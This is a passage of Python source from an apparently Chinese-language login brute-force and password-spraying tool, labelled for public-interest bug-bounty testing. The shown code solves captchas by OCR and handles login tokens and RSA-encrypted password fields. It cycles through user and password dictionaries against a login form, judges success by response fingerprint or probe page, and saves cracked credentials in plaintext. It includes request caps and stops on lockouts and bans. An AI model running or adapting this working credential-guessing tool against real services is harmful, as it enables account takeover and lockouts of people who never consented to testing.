                    "reason": ("与基线指纹全同 ⇒ 判失败" if same
                               else "指纹与基线存在差异 ⇒ 判成功")}
        if self.judge_mode == "probe":
            return self.judge_probe_check()
        return {"mode": self.judge_mode, "success": False,
                "reason": "未知判定模式 %r" % self.judge_mode}

    def judge_probe_check(self):
        """probe 判据：尝试后 GET --judge-probe，命中 --judge-probe-match ⇒ 判成功。"""
        self.counters["judge_probes"] += 1
        self.pace()
        try:
            resp = self.client.get(self.judge_probe_url,
                                   headers=httpx.Headers(self.base_pairs))
        except Exception as exc:
            return self._judge_probe_error("%s: %s" % (type(exc).__name__, exc))
        if resp.status_code != 200:
            return self._judge_probe_error("HTTP %d" % resp.status_code)
        text = self._decode_body(resp)
        matched = self.judge_probe_re.search(text) is not None
        self.judge_probe_consecutive_errors = 0
        return {"mode": "probe", "success": matched, "probe_status": resp.status_code,
                "probe_len": len(resp.content),
                "reason": ("探针页命中判据正则 ⇒ 判成功" if matched
                           else "探针页未命中判据正则 ⇒ 判失败")}

    def _judge_probe_error(self, reason):
        self.judge_probe_errors += 1
        self.judge_probe_consecutive_errors += 1
        info = {"mode": "probe", "success": False, "error": reason,
                "reason": "探针请求失败：%s" % reason}
        if self.judge_probe_consecutive_errors >= JUDGE_PROBE_ERR_BREAK:
            info["undetermined"] = True
            info["undetermined_reason"] = ("探针连续 %d 次失败 → 判定不可用"
                                           % self.judge_probe_consecutive_errors)
        return info

    def collect_judge_baseline(self):
        """建立判定基线：True=可判别；False=不可判别（调用方打印 JUDGE-UNDETERMINED，exit 3）。"""
        if self.judge_mode == "probe":
            return self._baseline_probe()
        if self.judge_mode == "diff":
            return self._baseline_diff()
        return True

    def _baseline_diff(self):
        """diff 基线：N 次故意错密码的控制请求，指纹必须彼此完全一致。"""
        user = self.judge_baseline_user or (self.userlist[0] if self.userlist else "admin")
        free = self.cap - self.counters["requests"]
        if free < 2:
            self.judge_undetermined_reason = (
                "剩余预算 %d 不足以建立控制组（至少 2 次；基线请求计入 --max-requests 预算）"
                % free)
            return False
        count = min(self.judge_baseline_n, free)
        if count < self.judge_baseline_n:
            out("[judge] 剩余预算 %d < --judge-baseline-n %d → 控制组收敛为 %d 次"
                % (free, self.judge_baseline_n, count))
        out("[judge] diff 基线：%d 次故意错密码控制请求（user=%s，计入登录预算）"
            % (count, user))
        fingerprints = []
        for index in range(1, count + 1):
            ok, code = self.acquire_captcha()
            if not ok:
                self.judge_undetermined_reason = "基线阶段验证码获取/识别失败"
                return False
            wrong_pwd = "dshbaseline_" + os.urandom(6).hex()
            seq = self.next_seq()
            self.counters["requests"] += 1
            result = self.send_attempt(seq, user, wrong_pwd, code, judge=False)
            self.log_attempt({
                "seq": seq, "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
                "user": user, "pwd": wrong_pwd, "status": result["status"],
                "elapsed": round(result["elapsed"], 3), "locked": result["locked"],
                "hit": False, "captcha_mode": self.ocr_mode, "judge_baseline": True,
                "remain": result["remain"], "error": result["error"],
                "raw": os.path.basename(result["raw_path"]) if result["raw_path"] else None,
            })
            if result["error"] is not None:
                self.judge_undetermined_reason = ("基线控制请求连接异常（#%d）: %s"
                                                  % (index, result["error"]))
                return False
            if result["locked"]:
                if self.branch == "spray":
                    self.locked_users.add(user)
                self.save_state(force=True)
                raise JudgeAbort("locked", "基线控制请求 #%d 命中锁定信号" % index)
            if result["status"] in BANNED_STATUS:
                self._hostctl_register_ban("HTTP %d during judge baseline (seq=%d)"
                                           % (result["status"], seq))
                self.save_state(force=True)
                raise JudgeAbort("banned", "基线控制请求 #%d HTTP %d" % (index, result["status"]))
            fingerprint = judge_fingerprint(result["resp"]) if result["resp"] is not None else None
            if result["raw_path"] is None and result["resp"] is not None:
                self.save_raw(seq, result["resp"], result["text"])
            fingerprints.append(fingerprint)
            self.save_state()
        if any(fp is None for fp in fingerprints) or len(set(
                json.dumps(fp, sort_keys=True) for fp in fingerprints)) != 1:
            self.judge_undetermined_reason = (
                "控制组指纹互不一致（%d 次控制请求得到 %d 种指纹）→ diff 判据无基线"
                % (len(fingerprints), len(set(json.dumps(fp, sort_keys=True)
                                              for fp in fingerprints))))
            return False
        self.judge_baseline_fp = fingerprints[0]
        out("[judge] 基线指纹（判定基准）: %s" % json.dumps(self.judge_baseline_fp,
                                                             ensure_ascii=False))
        return True

    def _baseline_probe(self):
        """probe 基线：登录前探针必须可达、结果一致且不命中（否则判据无判别力）。"""
        count = self.judge_baseline_n
        out("[judge] probe 基线：登录前 %d 次探针（不计登录预算，单独记 judge_probes）" % count)
        results = []
        for _index in range(count):
            self.counters["judge_probes"] += 1
            self.pace()
            try:
                resp = self.client.get(self.judge_probe_url,
                                       headers=httpx.Headers(self.base_pairs))
            except Exception as exc:
                self.judge_undetermined_reason = ("基线探针请求失败: %s: %s"
                                                  % (type(exc).__name__, exc))
                return False
            if resp.status_code != 200:
                self.judge_undetermined_reason = ("基线探针 HTTP %d（需 200）"
                                                  % resp.status_code)
                return False
            matched = self.judge_probe_re.search(self._decode_body(resp)) is not None
            results.append(matched)
        if len(set(results)) != 1:
            self.judge_undetermined_reason = "基线探针结果不一致（%s）" % results
            return False
        if results[0]:
            self.judge_undetermined_reason = (
                "基线探针（未登录状态）已命中判据正则 → 该判据无法区分登录与否")
            return False
        out("[judge] probe 基线一致且未命中 ⇒ 判据具备判别力")
        return True

    # ---------- 证据落盘 ----------

    def _validate_egress(self, tier, src, mode, proxy):
        """自洽校验（与 verify_egress.py:63-85 同源）。不自洽即 SystemExit——绝不写坏自证行。"""
        if tier not in EGRESS_TIERS:
            raise SystemExit("--egress-tier 非法：%r（合法 %s）" % (tier, "/".join(EGRESS_TIERS)))
        if tier == "B5":
            raise SystemExit("--egress-tier B5 是封存档（封存目标不得发出任何请求），本工具禁用")
        if src not in EGRESS_SRC_VALUES:
            raise SystemExit("自证 src 非法：%r（合法 %s）" % (src, "/".join(EGRESS_SRC_VALUES)))
        want = EGRESS_TIER_MODE[tier]
        if mode != want:
            raise SystemExit("自证不自洽：tier=%s 要求 mode=%s，实际 %s" % (tier, want, mode))
        if mode == "direct" and proxy != "none":
            raise SystemExit("自证不自洽：mode=direct 要求 proxy=none，实际 %r" % proxy)
        if mode in ("pool", "vps") and proxy == "none":
            raise SystemExit("自证不自洽：mode=%s 要求 proxy 非 none（否则即静默直连形态）" % mode)
        if "@" in proxy or "://" in proxy:
            raise SystemExit("自证 proxy 不得带凭据/协议：%r" % proxy)

    def egress_line(self):
        """规范自证行（格式与 workspace\tools\verify_egress.py:13 一致）。"""
        return "EGRESS tier=%s src=%s mode=%s proxy=%s" % (
            self.egress_tier, self.egress_src, self.egress_mode, self.egress_proxy)

    def save_raw(self, seq, resp, text):
        """命中/锁定/熔断响应的原始包另存（状态行+响应头+响应体＋末尾出口自证行）。"""
        path = os.path.join(self.save_dir, "resp_%d.txt" % seq)
        lines = ["HTTP/1.1 %d %s" % (resp.status_code, resp.reason_phrase)]
        for key, value in resp.headers.items():
            lines.append("%s: %s" % (key, value))
        with open(path, "w", encoding="utf-8", errors="replace") as fh:
            fh.write("\r\n".join(lines) + "\r\n\r\n" + text + "\r\n" + self.egress_line() + "\r\n")
        return path

    def save_error_raw(self, seq, error_text):
        """连接异常（无响应）时保存错误说明文件，便于取证对照（同样带出口自证行）。"""
        path = os.path.join(self.save_dir, "resp_%d.txt" % seq)
        with open(path, "w", encoding="utf-8", errors="replace") as fh:
            fh.write("[connection error / no response]\r\n%s\r\n%s\r\n" % (error_text, self.egress_line()))
        return path
        return path

    def next_seq(self):
        self.seq += 1
        return self.seq

    def log_attempt(self, row):
        with open(self.attempts_path, "a", encoding="utf-8") as fh:
            fh.write(json.dumps(row, ensure_ascii=False) + "\n")

    def write_success(self, user, pwd, seq, raw_name, captcha_mode):
        payload = {
            "user": user,
            "pwd": pwd,  # 内部取证文件：明文保存
            "attempt_seq": seq,
            "raw_response": raw_name,
            "url": self.url,
            "captcha_mode": captcha_mode,
            "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
            "note": "内部取证文件，凭据明文；对外报告需脱敏",
        }
        with open(self.success_path, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)

    # ---------- 状态（断点续跑） ----------

    def load_state(self):
        if not os.path.isfile(self.state_file):
            return
        try:
            with open(self.state_file, "r", encoding="utf-8") as fh:
                data = json.load(fh)
        except (OSError, ValueError) as exc:
            fail("state 文件损坏无法解析（拒绝续跑以防重复发包）: %s (%s)" % (self.state_file, exc))
        if data.get("url") != self.url:
            fail("state 文件属于其他 URL (%r) → 拒绝复用，防止跨目标重复发包；"
                 "请更换 --state-file" % (data.get("url"),))
        if data.get("branch") != self.branch:
            out("[warn] state.branch=%s 与本次 %s 不一致：已尝试集合仍用于防重发，计数器继续累计"
                % (data.get("branch"), self.branch))
        self.tried_list = [list(pair) for pair in (data.get("tried") or []) if isinstance(pair, list) and len(pair) == 2]
        self.tried_set = set(pair[0] + STATE_PAIR_SEP + pair[1] for pair in self.tried_list)
        self.locked_users = set(data.get("locked_users") or [])
        self.remain_skipped_users = set(data.get("remain_skipped_users") or [])
        stored = data.get("counters") or {}
        for key in self.counters:
            try:
                self.counters[key] = int(stored.get(key, 0))
            except (TypeError, ValueError):
                pass
        try:
            self.seq = int(data.get("seq") or 0)
        except (TypeError, ValueError):
            self.seq = 0
        out("[state] 续跑：已尝试 %d 组合，locked_users=%d，remain_skipped=%d，历史登录请求=%d"
            % (len(self.tried_list), len(self.locked_users), len(self.remain_skipped_users),
               self.counters["requests"]))

    def save_state(self, force=False):
        """逐次刷新写（原子替换 tmp→rename）。大集合时按间隔降频，终态强制落盘。"""
        if not force and len(self.tried_list) >= 2000:
            if self.seq - self._last_state_seq < max(1, len(self.tried_list) // 100):
                return
        payload = {
            "version": 1,
            "url": self.url,
            "branch": self.branch,
            "tried": self.tried_list,
            "locked_users": sorted(self.locked_users),
            "remain_skipped_users": sorted(self.remain_skipped_users),
            "counters": self.counters,
            "seq": self.seq,
            "updated_at": time.strftime("%Y-%m-%d %H:%M:%S"),
        }
        tmp = self.state_file + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=1)
        os.replace(tmp, self.state_file)
        self._last_state_seq = self.seq

    # ---------- 验证码 ----------

    def fetch_captcha(self):
        """拉取验证码图片字节；任何异常/非 200/内容过短 → None（走重试/熔断）。

        GET：原行为不变。POST（#4）：--captcha-body 作请求体（支持 {ts}/{ts_ms}/{nonce}）；
        响应为 JSON 时按 --captcha-img-jsonpath 取图片字段，base64 字符串（可带
        data:image/...;base64, 前缀）自动解码为图片字节供 OCR。
        """
        self.pace()
        try:
            if self.captcha_method == "POST":
                headers = httpx.Headers(self.base_pairs)
                body = None
                if self.captcha_body:
                    body_text = self.captcha_body
                    for ph, val in self._dynamic_values().items():
                        body_text = body_text.replace(ph, val)
                    try:
                        body, _meta = prepare_body(body_text, headers)
                    except (ValueError, FileNotFoundError):
                        return None
                resp = self.client.post(self.captcha_url, content=body, headers=headers)
            else:
                # GET 取图同样要带预建会话头（UA/Accept/用户 -H）：缺了它，取图请求与登录
                # POST 的请求指纹不一致，风控侧看到的是两个不同客户端，且拿到的图未必是
                # 登录流程配发的那张 → 验证码识别假阴性。
                resp = self.client.get(self.captcha_url, headers=httpx.Headers(self.base_pairs))
        except Exception:
            # 传输层异常（含代理池坏出口的 socksio.ProtocolError 等，不继承
            # httpx.HTTPError）一律按拉取失败返回 None（#3），走重试/熔断逻辑
            return None
        if resp.status_code != 200:
            return None
        if self.captcha_method == "POST" and self.captcha_img_jsonpath:
            try:
                parsed = json.loads(self._decode_body(resp))
            except (ValueError, TypeError):
                return None
            img = decode_captcha_image_field(dotted_get(parsed, self.captcha_img_jsonpath))
            if img is None or len(img) < 16:
                return None
            return img
        if len(resp.content) < 16:
            return None
        return resp.content

    def ocr_image(self, img_path):
        self.counters["captcha_ocr_calls"] += 1
        if not os.path.isfile(self.ocr_tool_path):
            return False, ""
        cmd = [sys.executable, self.ocr_tool_path, img_path]
        try:
            proc = subprocess.run(cmd, capture_output=True, timeout=60)
        except Exception:
            return False, ""
        if proc.returncode != 0:
            return False, ""
        lines = [line.strip() for line in
                 proc.stdout.decode("utf-8", "replace").splitlines() if line.strip()]
        text = lines[-1] if lines else ""
        return (True, text) if text else (False, "")

    def _save_captcha_img(self, index, content, tag="img"):
        path = os.path.join(self.save_dir, "captcha_%s_%d.png" % (tag, index))
        with open(path, "wb") as fh:
            fh.write(content)
        return path

    def get_captcha_fresh(self):
        """ocr 模式：现拉现识别，最多 OCR_TRIES_PER_ATTEMPT 次；失败返回 (False, "")。"""
        for _try in range(OCR_TRIES_PER_ATTEMPT):
            self.counters["captcha_pulls"] += 1
            img = self.fetch_captcha()
            if img is None:
                continue
            path = self._save_captcha_img(self.counters["captcha_pulls"], img)
            ok, text = self.ocr_image(path)
            if ok:
                return True, text
        return False, ""

    def init_reuse_captcha(self):
        """reuse 模式：开头拉一张 OCR 一次，全程复用。"""
        for _try in range(OCR_TRIES_PER_ATTEMPT):
            self.counters["captcha_pulls"] += 1
            img = self.fetch_captcha()
            if img is None:
                continue
            path = self._save_captcha_img(self.counters["captcha_pulls"], img)
            ok, text = self.ocr_image(path)
            if ok:
                return text
        return ""

    def _extract_token(self, text):
        """从预请求响应提取 token：--token-jsonpath 优先，否则 --token-regex 捕获组。"""
        if self.token_jsonpath:
            try:
                parsed = json.loads(text)
            except (ValueError, TypeError):
                return None
            value = dotted_get(parsed, self.token_jsonpath)
            if value is _MISSING or value is None:
                return None
            return str(value)
        if self.token_re is not None:
            m = self.token_re.search(text)
            if m and m.groups():
                return m.group(1)
        return None

    def fetch_token(self):
        """执行一次预请求并提取 token；失败返回 None。

        预请求不计入登录请求预算（单独计数 pre_requests，SUMMARY 输出）。
        """
        self.counters["pre_requests"] += 1
        self.pace()
        try:
            resp = self.client.get(self.pre_request_url)
        except Exception:
            return None
        if resp.status_code != 200:
            return None
        return self._extract_token(self._decode_body(resp))

    def run_probe(self):
        """--probe-captcha 独立探测：只拉验证码逐张 OCR，不发登录请求，不计登录预算。"""
        os.makedirs(self.save_dir, exist_ok=True)
        requested = self.args.probe_count
        count = min(max(1, requested), PROBE_COUNT_CAP)
        if requested > PROBE_COUNT_CAP:
            out("[probe] --probe-count=%d 超过硬上限，收敛为 %d" % (requested, PROBE_COUNT_CAP))
        out("[probe] 验证码探测开始：%d 次拉取（独立计数，不计入登录预算，不发登录请求）" % count)
        self.setup_client()
        values = []
        images = []
        t0 = time.perf_counter()
        try:
            for index in range(1, count + 1):
                self.counters["captcha_pulls"] += 1
                img = self.fetch_captcha()
                if img is None:
                    values.append(None)
                    out("[probe] #%d 拉取失败" % index)
                    continue
                images.append(img)
                path = self._save_captcha_img(index, img, tag="probe")
                ok, text = self.ocr_image(path)
                values.append(text if ok else None)
                out("[probe] #%d OCR=%s value=%r" % (index, "OK" if ok else "FAIL", text))
        finally:
            self.client.close()
        elapsed = time.perf_counter() - t0
        ok_values = [v for v in values if v]
        hit_rate = len(ok_values) / float(count) if count else 0.0
        images_identical = len(images) >= 2 and len(set(images)) == 1
        if images_identical:
            suggested = "reuse"
            note = "验证码图片固定（静态验证码），reuse 固定值复用可行"
        elif ok_values and len(set(ok_values)) == 1:
            suggested = "reuse"
            note = "OCR 识别值恒定，疑似静态值验证码，reuse 可行"
        elif hit_rate >= 0.6:
            suggested = "ocr"
            note = "OCR 命中率 %.0f%%，建议 ocr 模式" % (hit_rate * 100)
        else:
            suggested = "none"
            note = "OCR 命中率 %.0f%% 过低，ocr 模式不可靠；若验证码必填需人工处理" % (hit_rate * 100)
        verdict = {
            "captcha_url": self.captcha_url,
            "probe_count": count,
            "pull_ok": len(images),
            "ocr_hit_rate": round(hit_rate, 3),
            "values": values,
            "images_identical": images_identical,
            "suggested_ocr_mode": suggested,
            "note": note,
            "captcha_pulls": self.counters["captcha_pulls"],
            "captcha_ocr_calls": self.counters["captcha_ocr_calls"],
            "elapsed_sec": round(elapsed, 2),
            "login_requests_sent": 0,
        }
        verdict_path = os.path.join(self.save_dir, "captcha_verdict.json")
        with open(verdict_path, "w", encoding="utf-8") as fh:
            json.dump(verdict, fh, ensure_ascii=False, indent=2)
        out("[probe] verdict -> %s" % verdict_path)
        out("==== SUMMARY ====")
        out(json.dumps({"branch": self.branch, "verdict": "captcha_probe",
                        "probe_count": count, "ocr_hit_rate": verdict["ocr_hit_rate"],
                        "suggested_ocr_mode": suggested, "login_requests_sent": 0,
                        "verdict_file": verdict_path,
                        "elapsed_sec": verdict["elapsed_sec"]},
                       ensure_ascii=False, indent=2))
        out("[exit] code=0 verdict=captcha_probe")
        return EXIT_OK

    # ---------- dry-run ----------

    def _mask_body_text(self, text, pwd, chain_text):
        """请求计划体脱敏：把口令相关与链结果的出现替换为前2后2（stdout 脱敏纪律不变）。"""
        secrets = [s for s in (self._pwd_values(pwd)["{pwd_b64}"], self._transform_pwd(pwd),
                               pwd, chain_text) if s]
        masked = text
        for secret in sorted(set(secrets), key=len, reverse=True):
            masked = masked.replace(secret, mask_secret(secret))
        return masked

    def emit_dry_plan(self):
        """--dry-run 增量输出：链 DSL + 样例计算结果 + 完整请求计划（0 请求）。

        仅在使用增量参数（--chain/--judge/--pre/--captcha-regex/--captcha-ocr）时调用；
        未使用这些参数时 --dry-run 输出与扩展前完全一致。
        """
        if self.chain_ast is None and not self.judge_mode and not self.pre_urls \
                and self.captcha_text_re is None and not self.captcha_ocr_flag \
                and not self.rsa_key_list:
            return None
        sample = dict(self.dry_sample)
        user = sample.get("user", "admin")
        pwd = sample.get("pass", sample.get("pwd", "123456"))
        code = sample.get("captcha", "")
        extra = {key: value for key, value in sample.items()
                 if key not in ("user", "pass", "pwd", "captcha")}
        # 固定动态字段，保证「计划体」与「chain_result 行」用同一组动态值
        extra.setdefault("ts", str(int(time.time())))
        extra.setdefault("ts_ms", extra["ts"] + "000")
        extra.setdefault("nonce", "0" * 16)
        chain_text = None
        if self.chain_ast is not None:
            try:
                chain_text, is_bytes = chain_result_text(
                    chain_eval(self.chain_ast, self.chain_env(user, pwd, code, extra),
                               self.rsa_keys))
            except ChainError as exc:
                fail("--chain 求值失败（--dry-run 样例）: %s" % exc)
            out("[plan] chain_name=%s" % self.chain_placeholder)
            out("[plan] chain_dsl=%s" % self.chain_dsl)
            out("[plan] chain_sample=%s"
                % ", ".join("%s=%s" % (key, mask_secret(value) if key in ("pass", "pwd")
                                       else value) for key, value in sample.items()))
            out("[plan] chain_result=%s%s"
                % (chain_text, "  (链结果为二进制 → 按 base64 文本插入)" if is_bytes else ""))
        if self.rsa_key_list:
            out("[plan] rsa_keys=%s" % ", ".join("%s=%s" % (name, path)
                                                 for name, path in self.rsa_key_list))
            out("[plan] rsa_refs=%s rsa_scheme=PKCS#1 v1.5（随机填充：同一明文每次密文不同，"
                "样例密文见上方 chain_result，base64 文本）"
                % (", ".join(sorted(self.rsa_refs)) or "-"))
        if self.pre_urls:
            out("[plan] pre_urls=%s" % ", ".join(mask_url_credentials(url)
                                                for url in self.pre_urls))
            out("[plan] pre_regex=%s" % ", ".join("%s=%s" % (name, regex.pattern)
                                                  for name, regex in self.pre_regexes))
            out("[plan] pre_note=dry-run 不发请求：{NAME} 取 --dry-run-sample 同名值，缺失则空串")
            self.pre_values = {name: sample.get(name, "") for name, _re in self.pre_regexes}
        if self.captcha_text_re is not None or self.captcha_ocr_flag:
            out("[plan] captcha_url=%s captcha_regex=%s captcha_ocr=%s"
                % (mask_url_credentials(self.captcha_url),
                   self.captcha_text_re.pattern if self.captcha_text_re is not None else "-",
                   self.captcha_ocr_flag))
        if self.judge_mode:
            out("[plan] judge_mode=%s baseline_n=%d baseline_user=%s probe=%s probe_match=%s"
                % (self.judge_mode, self.judge_baseline_n,
                   self.judge_baseline_user or (self.userlist[0] if self.userlist else "admin"),
                   mask_url_credentials(self.judge_probe_url) or "-",
                   self.judge_probe_re.pattern if self.judge_probe_re is not None else "-"))
        plan_url, plan_body = self._substituted(user, pwd, code, extra)
        out("[plan] method=%s" % self.method)
        out("[plan] plan_user=%s plan_pwd=%s plan_captcha=%s"
            % (user, mask_secret(pwd), mask_secret(code) if code else "(空)"))
        out("[plan] plan_url=%s" % mask_url_credentials(plan_url))
        out("[plan] plan_body=%s" % self._mask_body_text(plan_body, pwd, chain_text))
        out("[plan] requests_sent=0（dry-run 不发任何请求）")
        info = {"plan": {"method": self.method, "url": mask_url_credentials(plan_url),
                         "body": self._mask_body_text(plan_body, pwd, chain_text),
                         "requests_sent": 0}}
        if self.chain_ast is not None:
            info["chain"] = {
                "dsl": self.chain_dsl,
                "name": self.chain_placeholder,
                "result": chain_text,
                "sample": {key: (mask_secret(value) if key in ("pass", "pwd") else value)
                           for key, value in sample.items()},
            }
        if self.rsa_key_list:
            info["rsa"] = {"scheme": "pkcs1v15",
                           "keys": [{"name": name, "path": path}
                                    for name, path in self.rsa_key_list],
                           "refs": sorted(self.rsa_refs)}
        if self.judge_mode:
            info["judge"] = {"mode": self.judge_mode, "baseline_n": self.judge_baseline_n}
        return info

    def run_dry(self):
        combos = self.combos_total()
        cap = self._cap()
        effective = min(combos, cap)
        est_sec = effective / self.rate if self.rate > 0 else 0.0
        out("[dry-run] branch=%s 字典: %d 用户 × %d 密码/用户" %
            (self.branch, len(self.userlist), self.pwds_per_user))
        out("[dry-run] 组合总数=%d 预算上限=%d 实际将尝试=%d 预估耗时=%.1fs (rate=%.1f rps)" %
            (combos, cap, effective, est_sec, self.rate))
        if self.branch == "full" and combos > FULL_BRANCH_GATE:
            out("[dry-run] 组合数 >%d：实际执行必须加 --confirm-full-branch，且仍受 --max-requests≤%d 硬上限"
                % (FULL_BRANCH_GATE, MAX_REQUESTS_CEILING))
        samples = list(self.iter_combos())[:5]
        out("[dry-run] 前 %d 组样本（pwd 显示 --pwd-transform 变换后值，按 stdout 策略脱敏）："
            % min(5, len(samples)))
        for user, pwd in samples:
            eff = self._transform_pwd(pwd)
            out("  - user=%s pwd=%s" % (user, mask_secret(eff)))
        summary = {
            "branch": self.branch, "verdict": "dry_run", "attempts": 0,
            "combos_total": combos, "budget_cap": cap, "effective_attempts": effective,
            "estimated_sec": round(est_sec, 2), "rate": self.rate,
            "dry_run": True, "requests_sent": 0, "pre_requests": 0,
        }
        # 增量扩展：仅在启用链/判定/预取/验证码文本化时打印计划并附加 SUMMARY 块
        plan_info = self.emit_dry_plan()
        if plan_info:
            summary.update(plan_info)
        out("==== SUMMARY ====")
        out(json.dumps(summary, ensure_ascii=False, indent=2))
        out("[exit] code=0 verdict=dry_run")
        return EXIT_OK

    # ---------- 主循环 ----------

    def banner(self):
        proxy_desc = mask_url_credentials(self.effective_proxy) if self.effective_proxy \
            else ("<trust_env>" if not self.args.no_proxy else "<disabled>")
        out("== login_bruteforce (公益SRC P1) ==")
        out("  url: %s" % mask_url_credentials(self.url))
        out("  branch=%s 组合总数=%d (%d 用户 × %d 密码/用户) 预算上限=%d" %
            (self.branch, self.combos_total(), len(self.userlist), self.pwds_per_user, self.cap))
        out("  method=%s captcha_mode=%s rate=%.2f timeout=%.0fs proxy=%s" %
            (self.method, self.ocr_mode, self.rate, self.timeout, proxy_desc))
        if self.captcha_method != "GET":
            out("  captcha_method=%s captcha_body=%r img_jsonpath=%s" %
                (self.captcha_method, self.captcha_body, self.captcha_img_jsonpath or "-"))
        if self.pre_request_url:
            out("  pre_request=%s token_mode=%s" %
                (mask_url_credentials(self.pre_request_url),
                 "refresh_each_attempt" if self.refresh_token else "once_at_start"))
        out("  save_dir=%s" % self.save_dir)
        out("  state_file=%s%s" % (self.state_file,
                                  "" if os.path.isfile(self.state_file) else "  (新建)"))
        if self.branch == "full" and self.combos_total() > FULL_BRANCH_GATE:
            out("  [gate] 组合数 >%d，--confirm-full-branch 已确认；上限仍为 min(--max-requests, %d)"
                % (FULL_BRANCH_GATE, MAX_REQUESTS_CEILING))

    def loop(self, cap):
        pending_user = None
        pending_kind = None
        self._loop_t0 = time.perf_counter()
        for user, pwd in self.iter_combos():
            # 时间闸（--max-seconds）：只拦截「发新请求」，已完成部分照常走下方落盘路径
            if self.args.max_seconds > 0 and \
                    (time.perf_counter() - self._loop_t0) >= self.args.max_seconds:
                out("[time-gate] 时间闸触发：本轮已运行 %.1fs >= --max-seconds %.0fs"
                    " → 停止发新请求，已完成部分落盘（state/attempts.jsonl 可续跑）"
                    % (time.perf_counter() - self._loop_t0, self.args.max_seconds))
                return "time_budget"
            if pending_user is not None:
                if user == pending_user:
                    self.skipped[pending_kind] += 1
                    continue
                pending_user = None
                pending_kind = None
            key = user + STATE_PAIR_SEP + pwd
            if key in self.tried_set:
                self.skipped["tried"] += 1
                continue
            if user in self.locked_users:
                self.skipped["locked"] += 1
                continue
            if self.branch == "spray" and user in self.remain_skipped_users:
                self.skipped["remain"] += 1
                continue
            if self._round_requests_done() >= cap:
                return "budget_exhausted"

            code = ""
            if self.refresh_token and self.pre_request_url:
                new_token = self.fetch_token()
                if new_token is not None:
                    self.token = new_token
            if self.captcha_text_re is not None or self.ocr_mode == "ocr":
                ok, code = self.acquire_captcha()
                if not ok:
                    self.counters["captcha_failed"] += 1
                    self.captcha_consecutive += 1
                    seq = self.next_seq()
                    self.log_attempt({
                        "seq": seq, "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
                        "user": user, "pwd": pwd, "status": None, "elapsed": 0.0,
                        "locked": False, "hit": False, "captcha_mode": "ocr",
                        "captcha_failed": True, "remain": None,
                        "error": "captcha_fetch_or_ocr_failed",
                    })
                    out("[CAPTCHA-FAIL] seq=%d user=%s 连续失败 %d/%d（未发包，不占登录预算）"
                        % (seq, user, self.captcha_consecutive, OCR_CONSECUTIVE_BREAK))
                    self.save_state(force=True)
                    if self.captcha_consecutive >= OCR_CONSECUTIVE_BREAK:
                        return "captcha_broken"
                    continue
                self.captcha_consecutive = 0
            elif self.ocr_mode == "reuse":
                code = self.fixed_code

            seq = self.next_seq()
            result = self.send_attempt(seq, user, pwd, code)
            self.counters["requests"] += 1
            self.round_requests += 1

            if result["error"] is not None:
                self.counters["conn_errors"] += 1
                self.conn_consecutive += 1
                err_path = self.save_error_raw(seq, result["error"])
                self.log_attempt({
                    "seq": seq, "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
                    "user": user, "pwd": pwd, "status": None,
                    "elapsed": round(result["elapsed"], 3),
                    "locked": False, "hit": False, "captcha_mode": self.ocr_mode,
                    "remain": None, "error": result["error"], "raw": os.path.basename(err_path),
                })
                out("[CONN-ERR] seq=%d user=%s %s (连续 %d/%d)"
                    % (seq, user, result["error"], self.conn_consecutive, CONN_ERROR_BREAK))
                self.save_state(force=True)
                if self.conn_consecutive >= CONN_ERROR_BREAK:
                    return "conn_error"
                continue
            self.conn_consecutive = 0

            if result.get("judge_undetermined"):
                self.judge_undetermined_reason = result["judge_undetermined"]
                out("[judge] 判定不可用: %s → 停止（JUDGE-UNDETERMINED）"
                    % self.judge_undetermined_reason)
                self.save_state(force=True)
                return "judge_error"

            hit = result["hit"]
            locked = result["locked"]
            row = {
                "seq": seq, "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
                "user": user, "pwd": pwd, "status": result["status"],
                "elapsed": round(result["elapsed"], 3),
                "locked": locked, "hit": hit, "captcha_mode": self.ocr_mode,
                "remain": result["remain"], "error": None,
                "raw": os.path.basename(result["raw_path"]) if result["raw_path"] else None,
            }
            if result.get("judge") is not None:
                row["judge"] = result["judge"]
            self.log_attempt(row)
            self.tried_list.append([user, pwd])
            self.tried_set.add(key)

            if hit:
                self.counters["hits"] += 1
                self.hits_detail.append({"user": user, "pwd": pwd, "seq": seq,
                                         "status": result["status"]})
                if self.counters["hits"] == 1:
                    self.write_success(user, pwd, seq,
                                       os.path.basename(result["raw_path"]) if result["raw_path"] else "",
                                       self.ocr_mode)
                out("[HIT] seq=%d user=%s pwd=%s status=%s -> SUCCESS.json"
                    % (seq, user, mask_secret(pwd), result["status"]))
                self.save_state(force=True)
                if self.args.stop_on_hit:
                    return "hit"
                continue

            if locked:
                out("[LOCK] seq=%d user=%s status=%s%s"
                    % (seq, user, result["status"],
                       " → 停该用户(spray)" if self.branch == "spray" else " → 全局熔断"))
                if self.branch == "spray":
                    self.locked_users.add(user)
                    self.save_state(force=True)
                    pending_user = user
                    pending_kind = "locked"
                    continue
                self.save_state(force=True)
                return "locked"

            if result["status"] in BANNED_STATUS:
                out("[BAN] seq=%d HTTP %d → 全局熔断 + hostctl register banned"
                    % (seq, result["status"]))
                self._hostctl_register_ban("HTTP %d during login bruteforce (seq=%d)"
                                           % (result["status"], seq))
                self.save_state(force=True)
                return "banned"

            if result["remain"] is not None and self.branch == "spray" \
                    and result["remain"] <= REMAIN_SKIP_THRESHOLD:
                self.remain_skipped_users.add(user)
                out("[REMAIN] seq=%d user=%s 剩余%d次机会 → 跳过该用户"
                    % (seq, user, result["remain"]))
                self.save_state(force=True)
                pending_user = user
                pending_kind = "remain"
                continue

            if seq == 1:
                out("[try 1] user=%s pwd=%s -> %s (%.2fs) hit=False locked=%s remain=%s"
                    % (user, mask_secret(pwd), result["status"], result["elapsed"],
                       locked, result["remain"]))
            if seq % 10 == 0:
                out("[progress] seq=%d req=%d/%s hits=%d locked=%d skipped(t/l/r)=%d/%d/%d conn_err=%d"
                    % (seq, self.counters["requests"], cap, self.counters["hits"],
                       len(self.locked_users), self.skipped["tried"], self.skipped["locked"],
                       self.skipped["remain"], self.counters["conn_errors"]))
            self.save_state()
        return None  # 字典耗尽

    def run_attempts(self):
        if self.branch == "full" and self.combos_total() > FULL_BRANCH_GATE \
                and not self.args.confirm_full_branch:
